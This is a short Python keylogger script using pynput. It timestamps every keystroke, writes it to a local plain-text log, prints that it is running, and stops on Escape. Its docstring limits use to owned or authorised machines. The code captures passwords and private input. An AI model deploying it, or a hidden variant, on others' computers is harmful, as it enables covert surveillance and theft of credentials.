"""
Simple keylogger - for educational and authorized use only.

LEGAL/ETHICAL NOTICE:
- Only use on computers you own or have explicit permission to monitor.
- Unauthorized use may be illegal. Use responsibly.
- Log file is stored in plain text in the current directory.
"""

from pynput import keyboard
from datetime import datetime

LOG_FILE = "keystrokes.log"


def on_press(key):
    """Called when a key is pressed. Logs the key to file."""
    try:
        char = key.char
    except AttributeError:
        # Special keys (Shift, Enter, etc.)
        char = f"[{key.name}]"

    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"{timestamp}  {char}\n"

    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(line)


def on_release(key):
    """Stop listener when Escape is pressed."""
    if key == keyboard.Key.esc:
        return False  # Stop the listener


def main():
    print("Keylogger started. Keystrokes are being saved to:", LOG_FILE)
    print("Press ESC to stop.\n")

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

    print("Stopped. Log saved to", LOG_FILE)


if __name__ == "__main__":
    main()
